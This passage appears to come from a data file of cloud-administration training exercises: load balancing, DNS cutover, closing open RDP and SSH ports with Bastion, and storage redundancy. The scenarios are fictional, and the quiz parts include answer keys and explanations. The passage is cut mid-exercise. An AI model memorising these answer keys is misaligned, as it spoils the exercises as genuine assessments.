          { id: "aa", label: "An active-active gateway (zone-redundant where available) with two tunnels" },
          { id: "both", label: "Both tunnels configured on the office firewall" },
          { id: "asn", label: "Different ASNs on the two sides if BGP is used" },
          { id: "drill", label: "A failover test in a quiet window: stop one tunnel, confirm traffic carries on, then restore it" },
          { id: "one", label: "Configure only the first tunnel, because the second is idle" },
          { id: "same", label: "The same ASN on both sides to keep things consistent" },
        ],
        answer: ["aa", "both", "asn", "drill"],
        explanation:
          "Lessons 5 and 6: active-active only helps if both tunnels are configured on the office device, a BGP session needs different ASNs, and a design is not finished until failure has been tested.",
      },
      {
        id: "doc",
        kind: "multi",
        lesson: 5,
        prompt: "What goes in the design document for the ticket? Choose all that apply.",
        options: [
          { id: "ranges", label: "The address ranges, gateway names and tunnel type" },
          { id: "keyloc", label: "Where the shared key is stored (not the key)" },
          { id: "cost", label: "A cost estimate: gateway hours and data leaving the cloud" },
          { id: "plan", label: "The failure plan, the test results and who to call" },
          { id: "key", label: "The shared key itself, so nobody loses it" },
        ],
        answer: ["ranges", "keyloc", "cost", "plan"],
        explanation:
          "Lesson 5: document the design, the failure plan and the cost, and keep the shared key in a secret store, never in a ticket or design document. Size from the published figures and remember that throughput is lower than the headline number.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "load-balancers-and-application-gateways",
    slug: "balance-traffic-with-a-cloud-load-balancer",
    ticket: {
      id: "REQ-3031",
      title: "Balance Traffic Across Two Web Servers",
      priority: "Normal",
      from: "Olivia Grant, Head of E-commerce",
      request:
        "The shop runs on two VMs, vm-web01 and vm-web02, but customers connect to vm-web01 only, so when it was patched last week the site went down. Put a load balancer in front, with health checks, and show me what happens when one server stops.",
      requirements: [
        "One public address",
        "Health probe on the site",
        "Both servers in the pool",
        "Test failover",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Olivia's note",
        kind: "email",
        body:
          "Subject: Shop outage\n\nHi,\nLast Tuesday the site was down for 40 minutes while vm-web01 was patched. Both servers have the same site and both are in rg-shop. Customers also tell us that sometimes their basket empties. Later this year we may want /api traffic on its own servers, and I have been told the site needs protection from attacks. Please keep it simple for now.\nThanks, Olivia",
      },
      {
        id: "app",
        title: "What the developers say about the site",
        kind: "note",
        body:
          "Plain HTTP on port 80 for now (TLS is planned). The site has a /health page that checks the database and returns 200 only if it can answer. Basket contents are kept in memory on whichever server handled the request. Product images are served from the same servers.",
      },
      {
        id: "nsg",
        title: "Rules on nsg-web (after the load balancer was created)",
        kind: "table",
        body:
          "Priority | Name | Source | Port | Action\n100 | AllowHttpInbound | Internet | 80 | Allow\n200 | DenyAllInbound-Custom | Any | Any | Deny\n65001 | AllowAzureLoadBalancerInBound | AzureLoadBalancer | Any | Allow (default)",
      },
      {
        id: "probes",
        title: "Backend health after the first test",
        kind: "log",
        body:
          "Probe: probe-http (HTTP, port 80, path /health) from 168.63.129.16\nvm-web01  Unhealthy  (no response)\nvm-web02  Unhealthy  (no response)\nSite request to the public address: timed out",
      },
    ],
    parts: [
      {
        id: "why",
        kind: "single",
        lesson: 1,
        prompt: "Why does the basket sometimes empty, and what should the design do about it?",
        options: [
          { id: "a", label: "The basket lives in one server's memory. Customers sent to the other server lose it, so keep the basket in a shared store and keep the servers stateless." },
          { id: "b", label: "The load balancer is too slow, so choose a larger SKU." },
          { id: "c", label: "Health probes delete session data, so turn them off." },
          { id: "d", label: "Two servers is too many, so remove one." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: servers in a pool should be identical and stateless. Keeping state in one server's memory means a user sent elsewhere loses it. Sticky sessions (lesson 2) only hide the problem.",
      },
      {
        id: "layer",
        kind: "table",
        lesson: 2,
        prompt: "Match each need to the service that provides it. Pick one for each need.",
        columns: ["Need", "Service"],
        rows: [
          { id: "spread", label: "Spread TCP connections on port 80 across two servers (today's ticket)", cells: [{ id: "spread", column: "Service" }] },
          { id: "paths", label: "Send /api to one pool and everything else to another (later this year)", cells: [{ id: "paths", column: "Service" }] },
          { id: "attacks", label: "Block SQL injection and cross-site scripting requests", cells: [{ id: "attacks", column: "Service" }] },
          { id: "images", label: "Serve product images from a location close to customers worldwide", cells: [{ id: "images", column: "Service" }] },
        ],
        options: [
          { id: "lb", label: "Azure Load Balancer (layer 4)" },
          { id: "agw", label: "Application Gateway (layer 7)" },
          { id: "waf", label: "Web application firewall on Application Gateway or Front Door" },
          { id: "cdn", label: "Front Door or a CDN" },
          { id: "tm", label: "A bigger VM size" },
        ],
        answer: { spread: "lb", paths: "agw", attacks: "waf", images: "cdn" },
        explanation:
          "Lessons 2, 4 and 5: layer 4 spreads connections by address and port, layer 7 routes by hostname or path, a WAF filters HTTP requests for common attacks, and a CDN caches content at edge locations. Start with the simplest service that meets the requirement.",
      },
      {
        id: "order",
        kind: "order",
        lesson: 1,
        prompt: "Put the build in order.",
        items: [
          { id: "test", label: "Stop the web service on one server and request the site several times" },
          { id: "rule", label: "Add the load balancing rule for port 80, using the probe" },
          { id: "pool", label: "Add both network interfaces to the backend pool" },
          { id: "nsg", label: "Allow the traffic and the probe in the network security group" },
          { id: "probe", label: "Create the HTTP health probe on /health" },
          { id: "lb", label: "Create a Standard static public IP and the load balancer with a frontend and empty pool" },
        ],
        answer: ["lb", "probe", "rule", "pool", "nsg", "test"],
        explanation:
          "Lessons 1 to 3: create the public address and load balancer, create the probe the rule refers to, add the rule, put the servers in the pool, open the security rules (the Standard load balancer is closed by default), and only then test failover.",
      },
      {
        id: "probe",
        kind: "single",
        lesson: 3,
        prompt: "Which health probe should the load balancer use for the shop?",
        options: [
          { id: "a", label: "HTTP on port 80, path /health" },
          { id: "b", label: "TCP on port 80" },
          { id: "c", label: "HTTP on port 80, path /admin/login" },
          { id: "d", label: "HTTP on port 80, path /images/logo.png" },
        ],
        answer: "a",
        explanation:
          "Lesson 3: an HTTP probe to a cheap, honest health endpoint proves the application and its database work. A TCP probe only proves something is listening, a login path fails every probe, and a static file stays healthy even when the app is broken.",
      },
      {
        id: "unhealthy",
        kind: "single",
        lesson: 3,
        prompt: "Both servers show Unhealthy although both are running the site. Read the rules on nsg-web. What fixes it?",
        options: [
          { id: "a", label: "Add an allow rule for the AzureLoadBalancer source (168.63.129.16) on port 80 with a priority lower than 200, so the custom deny no longer blocks the probe." },
          { id: "b", label: "Change the probe to TCP so the NSG is not involved." },
          { id: "c", label: "Delete the allow rule for the Internet." },
          { id: "d", label: "Add a second public IP to the load balancer." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: probe requests come from the platform address 168.63.129.16, and if a security rule blocks it every server looks unhealthy. The default allow rule at 65001 loses to the custom deny at priority 200, so the probe needs its own allow rule with a lower number.",
      },
      {
        id: "failover",
        kind: "single",
        lesson: 3,
        prompt: "You stop the web service on vm-web01 and wait for the probe's failure threshold. What should the test show?",
        options: [
          { id: "a", label: "vm-web01 is marked unhealthy and receives no new traffic, and every request still succeeds from vm-web02. Start the service again and check vm-web01 returns to the pool." },
          { id: "b", label: "Half of the requests fail until someone removes vm-web01 from the pool by hand." },
          { id: "c", label: "The load balancer stops sending traffic to both servers." },
          { id: "d", label: "The site works only after the public IP address changes." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: a server that fails the probe enough times in a row is taken out of rotation and returns when it passes again. Record this result in the ticket, and alert on unhealthy servers, not only on the site being down.",
      },
      {
        id: "waf",
        kind: "single",
        lesson: 4,
        prompt: "Later, Olivia asks for a web application firewall. How should it be introduced?",
        options: [
          { id: "a", label: "Start in detection mode, review what it would block, add exclusions for false positives, then switch to prevention. Keep the servers reachable only through the gateway." },
          { id: "b", label: "Switch straight to prevention mode, since it is a managed rule set." },
          { id: "c", label: "Use the WAF instead of patching the application." },
          { id: "d", label: "Put the Application Gateway in the same subnet as the web servers." },
        ],
        answer: "a",
        explanation:
          "Lesson 4: testing in detection mode avoids blocking real customers, a WAF reduces exposure but does not fix a vulnerable application, and the gateway needs its own dedicated subnet.",
      },
      {
        id: "cache",
        kind: "single",
        lesson: 5,
        prompt: "After a CDN is added, marketing replaces logo.png but customers still see the old one. What is the cause and the fix?",
        options: [
          { id: "a", label: "Edge locations keep the cached copy until its TTL expires. Purge the file, for example with az afd endpoint purge or a CloudFront invalidation, and use shorter TTLs on files that change." },
          { id: "b", label: "The health probe is failing, so restart the load balancer." },
          { id: "c", label: "The origin has been deleted, so rebuild the origin." },
          { id: "d", label: "Turn off the CDN for everything permanently." },
        ],
        answer: "a",
        explanation:
          "Lesson 5: a change to a file can take as long as the TTL to appear unless you purge it. Never cache pages that contain personal data, and keep the origin closed so the CDN cannot be bypassed.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "public-ips-dns-and-name-resolution",
    slug: "point-the-domain-at-the-new-app",
    ticket: {
      id: "CHG-3030",
      title: "Point the Domain at the New App",
      priority: "Normal",
      from: "Olivia Grant, Head of E-commerce",
      request:
        "We moved the shop to the cloud. When can we switch shop.example.com over? We cannot have customers landing on the old server, and we cannot have an outage during the Saturday promotion.",
      requirements: [
        "Lower the TTL before the change.",
        "Add the correct record.",
        "Keep the old server until switchover is verified.",
        "Test from outside and have a way back.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Olivia's note",
        kind: "email",
        body:
          "Subject: Shop go-live\n\nThe new app is ready in Azure. We would like the switch on Saturday at 02:00. Today is Thursday evening. Customers also use www.example.com, and I would like the bare example.com to follow the shop if its address ever changes. The old server stays on until we say so.\nOlivia",
      },
      {
        id: "zone",
        title: "Records in the example.com zone today",
        kind: "table",
        body:
          "Name | Type | Value | TTL\nshop | A | 198.51.100.20 (old server) | 3600\nwww | CNAME | shop.example.com | 3600\n@ | A | 198.51.100.20 (old server) | 3600",
      },
      {
        id: "ips",
        title: "Public IP addresses in rg-shop",
        kind: "table",
        body:
          "Name | SKU | Allocation | Address | Attached to\npip-shop | Standard | Static | 203.0.113.10 | Application Gateway agw-shop\npip-test | Standard | Dynamic | 203.0.113.55 | (nothing)\nVM private address | n/a | n/a | 10.40.1.4 | vm-app01",
      },
      {
        id: "check",
        title: "Saturday, after the switch",
        kind: "log",
        body:
          "Olivia's laptop (local resolver):  198.51.100.20, 1800 seconds left on the cache entry\nAuthoritative answer (zone name server):  203.0.113.10, TTL 300",
      },
      {
        id: "private",
        title: "Private zone status",
        kind: "table",
        body:
          "Zone | Virtual network links\ncorp.example.internal | vnet-core (auto-registration on)\n\nvm-app01 is in vnet-shop. From vm-app01: Resolve-DnsName db01.corp.example.internal returns \"DNS name does not exist\". The record db01 = 10.20.2.10 is in the zone.",
      },
    ],
    parts: [
      {
        id: "address",
        kind: "single",
        lesson: 1,
        prompt: "Which address should the shop's DNS record point at?",
        options: [
          { id: "a", label: "203.0.113.10 on pip-shop: a static Standard public IP attached to the gateway in front of the app." },
          { id: "b", label: "203.0.113.55 on pip-test: it is free and not in use." },
          { id: "c", label: "10.40.1.4: the VM's private address, which is the one the VM itself shows." },
          { id: "d", label: "Any of them; they all behave the same." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: point records at a static public address so the record stays correct. A dynamic address can change, and a private address is not reachable from the internet.",
      },
      {
        id: "ttl",
        kind: "single",
        lesson: 3,
        prompt: "The records have a 3600 second TTL. When should the TTL be lowered to 300?",
        options: [
          { id: "a", label: "At least one old TTL (an hour) before the change, so caches have already picked up the short TTL." },
          { id: "b", label: "At the moment of the switch, together with the new address." },
          { id: "c", label: "After the switch, once customers complain." },
          { id: "d", label: "Never; the TTL is set by the registrar and cannot be changed." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: resolvers cache the answer for the old TTL, so a lower TTL helps only if it was in place at least one old-TTL period before the change. Thursday evening leaves plenty of time before Saturday 02:00.",
      },
      {
        id: "records",
        kind: "table",
        lesson: 3,
        prompt: "Choose the record type for each name after the change.",
        columns: ["Record type"],
        rows: [
          { id: "shop", label: "shop.example.com, pointing at 203.0.113.10", cells: [{ id: "shopc", column: "Record type" }] },
          { id: "www", label: "www.example.com, following shop.example.com", cells: [{ id: "wwwc", column: "Record type" }] },
          { id: "apex", label: "example.com (the apex), following the public IP resource", cells: [{ id: "apexc", column: "Record type" }] },
        ],
        options: [
          { id: "a", label: "A record" },
          { id: "cname", label: "CNAME record" },
          { id: "alias", label: "Alias record" },
          { id: "ns", label: "NS record" },
        ],
        answer: { shopc: "a", wwwc: "cname", apexc: "alias" },
        explanation:
          "Lesson 3: an A record maps a name to an IPv4 address, a CNAME maps a name to another name, and the apex cannot hold a CNAME, so use an alias record (or an A record) there. An alias follows the cloud resource if its address changes.",
      },
      {
        id: "order",
        kind: "order",
        lesson: 3,
        prompt: "Put the change plan in order.",
        items: [
          { id: "switch", label: "Saturday 02:00: change shop to 203.0.113.10" },
          { id: "verify", label: "Check the answer from the zone's name server and from outside the company network" },
          { id: "lower", label: "Thursday: lower the TTL on shop, www and the apex to 300" },
          { id: "wait", label: "Wait at least one hour, the length of the old TTL" },
          { id: "retire", label: "Raise the TTL again and retire the old server only once the shop is verified" },
        ],
        answer: ["lower", "wait", "switch", "verify", "retire"],
        explanation:
          "Lesson 3: lower the TTL ahead of time, switch, verify, and keep the old server until you have checked, so you can switch back.",
      },
      {
        id: "cache",
        kind: "single",
        lesson: 5,
        prompt: "Olivia's laptop still shows the old address, but the zone's name server returns the new one. What is going on?",
        options: [
          { id: "a", label: "The change is correct. The laptop's resolver has the old answer cached with 1800 seconds left; it will expire, and flushing the cache helps." },
          { id: "b", label: "The record is wrong and must be changed again." },
          { id: "c", label: "Azure DNS is down." },
          { id: "d", label: "The new app has crashed." },
        ],
        answer: "a",
        explanation:
          "Lesson 5: compare the local resolver with the authoritative server. When they differ and the authoritative answer is right, a cache holds the old answer until its TTL runs out. Changing the record again only makes the picture harder to read.",
      },
      {
        id: "rollback",
        kind: "single",
        lesson: 5,
        prompt: "If the new app fails its check after the switch, what is the safe way back?",
        options: [
          { id: "a", label: "Set the shop record back to 198.51.100.20; the old server is still running and the TTL is still 300, so customers return within minutes." },
          { id: "b", label: "Delete the zone and start again." },
          { id: "c", label: "Raise the TTL to 86400 first." },
          { id: "d", label: "Turn off the old server so customers have to use the new one." },
        ],
        answer: "a",
        explanation:
          "Lessons 3 and 5: the old server and the short TTL are what make a rollback quick. Deleting the zone or the old server removes the way back.",
      },
      {
        id: "private",
        kind: "single",
        lesson: 4,
        prompt: "From vm-app01, db01.corp.example.internal does not resolve although the record exists. What is the fix?",
        options: [
          { id: "a", label: "Add a virtual network link from corp.example.internal to vnet-shop; peering with vnet-core does not share the link." },
          { id: "b", label: "Create the record again as a public record in example.com." },
          { id: "c", label: "Point vm-app01 at a public resolver." },
          { id: "d", label: "Turn off auto-registration on vnet-core." },
        ],
        answer: "a",
        explanation:
          "Lesson 4: a private zone answers only for virtual networks linked to it, and each network needs its own link. A public record would publish an internal name.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "network-security-groups-and-firewalls",
    slug: "close-the-open-management-ports",
    ticket: {
      id: "INC-3028",
      title: "Close the Open Management Ports",
      priority: "Critical",
      from: "Nina Haas, Security Analyst",
      request:
        "Our external scan shows ports 3389 and 22 open to everyone on the web servers. Please fix it today, and make sure the admins can still get in.",
      requirements: [
        "No management ports open to the internet.",
        "Admins still able to connect.",
        "Document each rule changed.",
        "Verify with a test.",
      ],
    },
    evidence: [
      {
        id: "scan",
        title: "Nina's scan report",
        kind: "email",
        body:
          "Subject: External scan, Contoso Shop\n\nHi,\nThe weekly scan found management ports reachable from the internet on the shop's web tier (vnet-orders, subnet snet-web, VMs vm-web01 and vm-web02).\n  TCP 3389 (RDP): open\n  TCP 22 (SSH): open\nThe admins work from home on changing addresses, so we cannot simply list their IP addresses. The office range is 203.0.113.0/24, but nobody should need to be in the office to fix a server at night.\nThanks, Nina",
      },
      {
        id: "rules",
        title: "Rules in nsg-web (associated with snet-web)",
        kind: "table",
        body:
          "Priority | Name | Source | Destination port | Access\n100 | allow-rdp-any | * | 3389 | Allow\n110 | allow-ssh-any | Internet | 22 | Allow\n200 | allow-https-in | Internet | 443 | Allow\n65000 | AllowVnetInBound | VirtualNetwork | * | Allow\n65001 | AllowAzureLoadBalancerInBound | AzureLoadBalancer | * | Allow\n65500 | DenyAllInBound | * | * | Deny",
      },
      {
        id: "proposal",
        title: "A colleague's proposed fix",
        kind: "note",
        body:
          "Add a new rule: deny-rdp-any, priority 400, Inbound, Deny, TCP, source *, port 3389. \"That blocks RDP and we leave the rest alone.\"",
      },
      {
        id: "aws",
        title: "Same finding in the AWS test account",
        kind: "log",
        body:
          "$ aws ec2 describe-security-groups --group-ids sg-0123456789abcdef0 --query \"SecurityGroups[].IpPermissions[].{port:FromPort, cidr:IpRanges[].CidrIp}\"\n\nport   cidr\n22     0.0.0.0/0\n443    0.0.0.0/0",
      },
    ],
    parts: [
      {
        id: "find",
        kind: "multi",
        lesson: 1,
        prompt: "Which rules in nsg-web are the findings Nina's scan reported?",
        options: [
          { id: "a", label: "allow-rdp-any (priority 100): RDP allowed from any source." },
          { id: "b", label: "allow-ssh-any (priority 110): SSH allowed from the Internet tag." },
          { id: "c", label: "allow-https-in (priority 200): the shop's own web traffic." },
          { id: "d", label: "DenyAllInBound (priority 65500): the default catch-all." },
        ],
        answer: ["a", "b"],
        explanation:
          "Lesson 1: a rule is a problem when it allows a management port (3389 or 22) from * or the Internet tag. Port 443 from the Internet is how customers reach the shop, and DenyAllInBound is the safe default.",
      },
      {
        id: "priority",
        kind: "single",
        lesson: 2,
        prompt: "Will the colleague's new deny rule at priority 400 close port 3389?",
        options: [
          { id: "a", label: "No. allow-rdp-any at priority 100 matches first and the NSG stops looking, so the deny is never reached." },
          { id: "b", label: "Yes. A Deny always beats an Allow, whatever the priority." },
          { id: "c", label: "Yes. Higher priority numbers are processed first." },
          { id: "d", label: "No, because NSGs cannot contain Deny rules." },
        ],
        answer: "a",
        explanation:
          "Lesson 2: priority runs from 100 to 4096, the lowest number is processed first, and the first match decides. The fix is to remove or narrow the Allow, not to add a Deny after it.",
      },
      {
        id: "access",
        kind: "single",
        lesson: 5,
        prompt: "The admins work from changing home addresses. Which approach closes the ports and keeps their access?",
        options: [
          { id: "a", label: "Use Azure Bastion (a subnet named AzureBastionSubnet and a Bastion host) so admins reach RDP and SSH over TLS on 443, then remove the public management rules." },
          { id: "b", label: "Change allow-rdp-any to source Internet so it looks more specific." },
          { id: "c", label: "Delete nsg-web so there are no rules to scan." },
          { id: "d", label: "Move allow-rdp-any to priority 90 so it is checked first." },
        ],
        answer: "a",
        explanation:
          "Lesson 5: Bastion gives browser-based RDP and SSH with no public IP on the VM and no open management port. Internet is just as wide as *, and deleting the NSG leaves the subnet with no filter of your own.",
      },
      {
        id: "order",
        kind: "order",
        lesson: 5,
        prompt: "Put the change in an order that never locks the admins out.",
        items: [
          { id: "remove", label: "Remove allow-rdp-any and allow-ssh-any from nsg-web" },
          { id: "bastion", label: "Create AzureBastionSubnet, a public IP for Bastion, and the Bastion host" },
          { id: "record", label: "Write the change record: rules removed, why, and the test result" },
          { id: "verify", label: "Run a flow check from an internet address against port 3389 and port 22" },
          { id: "test", label: "Confirm an admin can open an RDP and an SSH session to vm-web01 through Bastion" },
        ],
        answer: ["bastion", "test", "remove", "verify", "record"],
        explanation:
          "Lesson 5: removing the public rule before Bastion works is the classic lock-out. Build and prove the new route first, then remove the old rules, verify, and write it down.",
      },
      {
        id: "flows",
        kind: "table",
        lesson: 2,
        prompt: "After the fix, what should an IP flow check report for each connection to vm-web01? Pick the result.",
        columns: ["Result"],
        rows: [
          { id: "r1", label: "Internet address 198.51.100.7 to TCP 3389", cells: [{ id: "r1c1", column: "Result" }] },
          { id: "r2", label: "Internet address 198.51.100.7 to TCP 443", cells: [{ id: "r2c1", column: "Result" }] },
          { id: "r3", label: "Bastion subnet address 10.30.250.5 to TCP 3389", cells: [{ id: "r3c1", column: "Result" }] },
        ],
        options: [
          { id: "deny", label: "Denied by DenyAllInBound" },
          { id: "https", label: "Allowed by allow-https-in" },
          { id: "vnet", label: "Allowed by AllowVnetInBound" },
          { id: "old", label: "Denied by allow-rdp-any" },
        ],
        answer: { r1c1: "deny", r2c1: "https", r3c1: "vnet" },
        explanation:
          "Lesson 2: once the public rules are gone, internet traffic to 3389 falls through to the default DenyAllInBound, customers still match allow-https-in, and Bastion sits inside the virtual network so the default AllowVnetInBound permits it. Network Watcher's IP flow verify names the rule that decides.",
      },
      {
        id: "record",
        kind: "multi",
        lesson: 5,
        prompt: "What belongs in the change record for Nina?",
        options: [
          { id: "a", label: "The names of the two rules removed and the reason." },
          { id: "b", label: "The before and after flow-check results that prove 3389 and 22 are denied from the internet." },
          { id: "c", label: "The name of the Bastion host admins now use." },
          { id: "d", label: "The admins' passwords, so the next person can sign in." },
        ],
        answer: ["a", "b", "c"],
        explanation:
          "Lesson 5: record what changed, why and the evidence it worked, and where access moved to. Never put credentials in a ticket.",
      },
      {
        id: "aws",
        kind: "single",
        lesson: 4,
        prompt: "In the AWS test account, port 22 is open to 0.0.0.0/0 on a security group. How is it closed?",
        options: [
          { id: "a", label: "Revoke the 0.0.0.0/0 port 22 ingress rule, and use Systems Manager Session Manager for shell access." },
          { id: "b", label: "Add a deny rule for 0.0.0.0/0 on port 22 to the security group." },
          { id: "c", label: "Raise the rule's priority number." },
          { id: "d", label: "Do nothing: security groups are stateful so the port is safe." },
        ],
        answer: "a",
        explanation:
          "Lesson 4: a security group has allow rules only and no priorities, so you close a port by removing the allow. Session Manager gives shell access with no inbound port.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "storage-accounts-and-object-storage",
    slug: "set-up-storage-for-company-documents",
    ticket: {
      id: "REQ-3035",
      title: "Set Up Storage for Company Documents",
      priority: "Normal",
      from: "Grace Liu, HR Coordinator",
      request:
        "We scan contracts and need somewhere safe to keep them for seven years. Please set up the storage and tell me, in plain words, why you chose that redundancy.",
      requirements: [
        "Survive a data centre loss",
        "Private by default",
        "Tagged",
        "Explain the redundancy choice",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Grace's note",
        kind: "email",
        body:
          "Subject: Scanned contracts\n\nHi,\nHR scans about 40 signed contracts a week and then rarely opens them again, mostly when a dispute comes up. The law says we must keep them for seven years and must be able to prove nobody changed them. Today they sit on a USB drive in a cupboard, which is not good enough.\nThe board's rule is that a fire or power cut at one data centre must not lose them. A whole-region disaster is not something we are budgeting for. Only HR should be able to open the files, and the cost should be charged to HR.\nThanks, Grace",
      },
      {
        id: "options",
        title: "Redundancy options, relative cost per GB",
        kind: "table",
        body:
          "Option | Copies | Relative cost\nLRS | 3 copies in one data centre | 1.0\nZRS | 3 zones in the primary region | 1.25\nGRS | LRS in the primary plus a copy in the paired region | 2.0\nGZRS | ZRS in the primary plus a copy in the paired region | 2.5",
      },
      {
        id: "draft",
        title: "A colleague's draft settings",
        kind: "log",
        body:
          "Name: HR-Contracts\nKind: StorageV2, Premium\nRedundancy: LRS\nAnonymous blob access: Allowed (\"so Grace can send links\")\nAccess: account key shared with the HR team\nTags: none\nAccess tier: Hot, kept for 7 years",
      },
    ],
    parts: [
      {
        id: "type",
        kind: "single",
        lesson: 1,
        prompt: "Scanned PDFs are written once and fetched by name over HTTPS. Which kind of storage fits?",
        options: [
          { id: "a", label: "Block storage: a managed disk attached to a VM" },
          { id: "b", label: "File storage: an SMB share mapped as a drive" },
          { id: "c", label: "Object storage: blobs in a storage account" },
          { id: "d", label: "A database table holding the PDF bytes" },
        ],
        answer: "c",
        explanation:
          "Lesson 1: object storage is built for large amounts of data that are written once and read many times, fetched by name over HTTPS. A disk or a share suits data that a server edits in place.",
      },
      {
        id: "name",
        kind: "single",
        lesson: 2,
        prompt: "Which name can the storage account really have?",
        options: [
          { id: "a", label: "HR-Contracts" },
          { id: "b", label: "stcontracts01" },
          { id: "c", label: "hr_contracts_scans_archive_2026" },
          { id: "d", label: "st" },
        ],
        answer: "b",
        explanation:
          "Lesson 2: a storage account name is globally unique, 3 to 24 characters, lowercase letters and numbers only. Capitals and hyphens, underscores and a 31-character name all break the rule, and two characters is too short.",
      },
      {
        id: "redundancy",
        kind: "table",
        lesson: 3,
        prompt: "Match each redundancy level to the biggest failure it survives.",
        columns: ["Redundancy", "Biggest failure survived"],
        rows: [
          { id: "lrs", label: "LRS", cells: [{ id: "lrs", column: "Biggest failure survived" }] },
          { id: "zrs", label: "ZRS", cells: [{ id: "zrs", column: "Biggest failure survived" }] },
          { id: "grs", label: "GRS", cells: [{ id: "grs", column: "Biggest failure survived" }] },
        ],
        options: [
          { id: "disk", label: "A failed disk or rack, but not the loss of the data centre" },
          { id: "zone", label: "The loss of a data centre (zone), but not the whole region" },
          { id: "region", label: "The loss of the whole primary region" },
        ],
        answer: { lrs: "disk", zrs: "zone", grs: "region" },
        explanation:
          "Lesson 3: LRS keeps three copies in one data centre, ZRS spreads them over three availability zones, and GRS adds a copy in the paired region. Each step protects against a bigger failure.",
      },
      {
        id: "choice",
        kind: "single",
        lesson: 3,
        prompt: "Which redundancy matches Grace's requirement at the lowest cost?",
        options: [
          { id: "a", label: "LRS, because it is the cheapest" },
          { id: "b", label: "ZRS: it survives the loss of a data centre and a region-wide disaster is not required" },
          { id: "c", label: "GZRS, to be safe against everything" },
          { id: "d", label: "No redundancy setting is needed, because the cloud never loses data" },
        ],
        answer: "b",
        explanation:
          "Lesson 3 and 5: \"survive a data centre loss\" needs ZRS or better, and GRS or GZRS only when a region loss must be survived. Pick the redundancy that matches the impact and write the reason in the ticket.",
      },
      {
        id: "settings",
        kind: "multi",
        lesson: 5,
        prompt: "Which settings go on the new account? Choose all that apply.",
        options: [
          { id: "gp2", label: "Standard general-purpose v2" },
          { id: "noanon", label: "Anonymous blob access turned off" },
          { id: "tls", label: "Secure transfer required, minimum TLS 1.2" },
          { id: "tags", label: "Tags for owner (hr) and cost centre" },
          { id: "premium", label: "A Premium account, because it sounds better" },
          { id: "anon", label: "Anonymous access allowed so Grace can send links" },
        ],
        answer: ["gp2", "noanon", "tls", "tags"],
        explanation:
          "Lessons 2 and 5: a standard v2 account is the usual choice, and Premium costs more for low latency that rarely read contracts do not need. Make it private by default and tag it so the bill can be traced to HR.",
      },
      {
        id: "access",
        kind: "single",
        lesson: 4,
        prompt: "How should the HR team get into the container?",
        options: [
          { id: "a", label: "Give each person the account key so they can upload with it" },
          { id: "b", label: "Assign the HR group the Storage Blob Data Contributor role and sign in with Entra ID" },
          { id: "c", label: "Give the HR group the Owner role on the subscription" },
          { id: "d", label: "Make the container public and share the URL" },
        ],
        answer: "b",
        explanation:
          "Lesson 4: prefer identity-based access with a data role. The account key gives full control of the whole account, and Owner on the subscription does not by itself grant access to blob data.",
      },
      {
        id: "tier",
        kind: "single",
        lesson: 4,
        prompt: "The contracts are rarely read after the first month. What should the account do about cost?",
        options: [
          { id: "a", label: "Keep everything in Hot for seven years" },
          { id: "b", label: "Add a lifecycle rule: move to Cool after 30 days and Archive later, remembering archived blobs need hours to be restored" },
          { id: "c", label: "Delete each file after 30 days to save money" },
          { id: "d", label: "Move to a Premium account so reads are cheaper" },
        ],
        answer: "b",
        explanation:
          "Lessons 4 and 5: lifecycle rules move blobs to cooler tiers by age. Pick the cheapest tier that meets the access pattern, but remember that Archive needs rehydration before a file can be read.",
      },
      {
        id: "retention",
        kind: "single",
        lesson: 4,
        prompt: "Grace must prove nobody changed or deleted a contract for seven years, and redundancy copies a deletion too. Which feature meets that?",
        options: [
          { id: "a", label: "Immutable storage with a time-based retention policy" },
          { id: "b", label: "GZRS, because copies make deletion impossible" },
          { id: "c", label: "A lifecycle rule that deletes after seven years" },
          { id: "d", label: "Telling HR not to delete anything" },
        ],
        answer: "a",
        explanation:
          "Lessons 3 and 4: redundancy protects against hardware and facility loss, not against deletion, because the delete is replicated. Immutable storage stops anyone, including administrators, from changing or deleting data until the date. Test any retention lock on dummy data first, because it cannot be removed.",
      },
      {
        id: "order",
        kind: "order",
        lesson: 5,
        prompt: "Put the build steps in order.",
        items: [
          { id: "check", label: "Check the settings: SKU, public access, TLS and tags" },
          { id: "container", label: "Create the scans container" },
          { id: "decide", label: "Decide type, redundancy and tier from the requirement, and write the reason down" },
          { id: "account", label: "Create the storage account with those settings" },
          { id: "role", label: "Assign HR the data role and upload a test file" },
        ],
        answer: ["decide", "account", "container", "role", "check"],
        explanation:
          "Lesson 5: start from the requirement and record the decision, then build, grant access and confirm the result with az storage account show before closing the ticket.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "enterprise-network-architecture",
    slug: "resolve-private-names-from-the-office",
    ticket: {
      id: "INC-3039",
      title: "Resolve Private Names From the Office",
      priority: "High",
      from: "Marcus Webb, IT Manager",
      request:
        "Since the shop's storage account got a private endpoint, office PCs on the VPN cannot open it: the name still resolves to a public address and the connection is refused. Fix the name resolution from the office, and tell me how the same design should look in AWS.",
      requirements: [
        "Office PCs get the private address",
        "Azure VMs can still find office servers",
        "No DNS servers on VMs",
        "Explain the AWS equivalent",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Marcus's note",
        kind: "email",
        body:
          "Subject: Storage account unreachable from the office\n\nHi,\nThe Azure VMs reach the storage account fine since Priya added the private endpoint. From my desk on the VPN the connection is refused. The office DNS servers are 192.168.10.10 and 192.168.10.11 and the domain is corp.example.com. Azure VMs also need to find the office file servers by name.\nThanks, Marcus",
      },
      {
        id: "lookup",
        title: "Name lookups from an office PC and an Azure VM",
        kind: "log",
        body:
